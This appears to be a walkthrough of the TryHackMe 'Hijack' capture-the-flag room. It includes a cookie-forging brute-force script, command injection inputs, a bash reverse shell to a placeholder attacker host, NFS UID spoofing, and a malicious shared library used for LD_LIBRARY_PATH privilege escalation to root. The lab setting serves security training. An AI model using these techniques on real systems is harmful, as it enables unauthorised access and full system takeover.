
# Hijack

> TryHackMe room: https://tryhackme.com/room/hijack

Comprehensive walkthrough covering reconnaissance, authentication bypass, command execution, lateral movement, and privilege escalation.

## Attack Flow

1. [Reconnaissance](#1-reconnaissance)
2. [Web App & Cookie Inspection](#2-web-application-analysis--cookie-inspection)
3. [NFS Looting](#3-mounting-nfs-storage--finding-credentials)
4. [FTP Loot & Cookie Forgery](#4-ftp-user-access)
5. [Admin Panel Takeover](#5-cookie-manipulation-and-admin-access)
6. [Command Injection](#6-command-injection-on-admin-page)
7. [Reverse Shell](#7-reverse-shell-to-kali-machine)
8. [Local Enumeration](#8-enumeration-and-rick-credentials-discovery)
9. [SSH as Rick](#9-ssh-to-rick-user-and-capture-the-user-flag)
10. [Privilege Escalation](#10-privilege-escalation-to-root)
11. [Root Flag](#11-captured-the-root-flag)

---

## 1. Reconnaissance

Scan the target for open ports and services:

```bash
nmap -p- -sV -O TARGET_IP
```

Findings: FTP, SSH, HTTP (Apache/PHP), and NFS; OS fingerprint Linux 4.4.

## 2. Web Application Analysis & Cookie Inspection

Sign up as a new user, capture the `PHPSESSID` cookie, and decode it:

```bash
echo "dXNlcjplMTBhZGMzOTQ5YmE1OWFiYmU1NmUwNTdmMjBmODgzZQ==" | base64 -d
```

Observation: session cookie is simply `username:md5(password)`; no server-side validation.

## 3. Mounting NFS Storage & Finding Credentials

```bash
showmount -e TARGET_IP
sudo mkdir -p /mnt/nfs
sudo mount -t nfs TARGET_IP:/exported_path /mnt/nfs
ls -la /mnt/nfs
```

Encountered UID mismatch; create a matching user to read the share:

```bash
sudo useradd hijack -u 1003 -m -s /bin/bash
sudo su - hijack
```

Result: discovered an admin note listing FTP credentials.

## 4. FTP User Access

Use the recovered credentials to grab artifacts such as `.from_admin.txt` and `.passwords_list.txt`.

## 5. Cookie Manipulation and Admin Access

Automate MD5 + Base64 generation for each candidate password and test the admin panel:

```python
import hashlib, base64, requests

url = "http://TARGET_IP/administration.php"
username = "admin"
password_file = ".passwords_list.txt"

with open(password_file, "r") as handle:
    passwords = [line.strip() for line in handle]

for password in passwords:
    md5_hash = hashlib.md5(password.encode()).hexdigest()
    session_str = f"{username}:{md5_hash}"
    session_b64 = base64.b64encode(session_str.encode()).decode()
    cookies = {"PHPSESSID": session_b64}
    response = requests.get(url, cookies=cookies)
    if "access denied" not in response.text.lower():
        print(f"Success with password: {password}")
        break
```

Outcome: authenticated to `/administration.php` as admin.

## 6. Command Injection on Admin Page

The service status form executes user-supplied commands. Quick proof-of-concept:

```
ssh; id
ssh; whoami
```

Verified code execution as `www-data`.

## 7. Reverse Shell to Kali Machine

Listener on attacker box:

```bash
nc -lvnp 4444
```

Payload delivered through the vulnerable form:

```
bash -c 'bash -i >& /dev/tcp/KALI_IP/4444 0>&1'
```

Result: interactive shell as `www-data`.

## 8. Enumeration and Rick Credentials Discovery

```bash
ls /var/www/html
cat /var/www/html/config.php
```

`config.php` exposed Rick’s SSH credentials.

## 9. SSH to Rick User and Capture the User Flag

```bash
ssh rick@TARGET_IP
cat /home/rick/user.txt
```

User flag collected.

## 10. Privilege Escalation to Root

### a. Sudo Permissions

```bash
sudo -l
```

Rick can run `/usr/sbin/apache2` as root while preserving `LD_LIBRARY_PATH`.

### b. LD_LIBRARY_PATH Hijack

```c
// libcrypt.c
#include <stdio.h>
#include <stdlib.h>

void __attribute__ ((constructor)) init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
```

Compile and stage:

```bash
gcc -fPIC -shared -o libcrypt.so.1 libcrypt.c
mkdir /tmp/evil
cp libcrypt.so.1 /tmp/evil/
```

Trigger sudo with the poisoned library:

```bash
sudo LD_LIBRARY_PATH=/tmp/evil /usr/sbin/apache2 -f /etc/apache2/apache2.conf -d /etc/apache2
```

Immediate root shell.

## 11. Captured the Root Flag

```bash
cat /root/root.txt
```

Mission complete. Chain involved network recon, NFS credential harvesting, cookie forgery, command injection, reverse shell, credential reuse, and LD_LIBRARY_PATH hijacking for privilege escalation.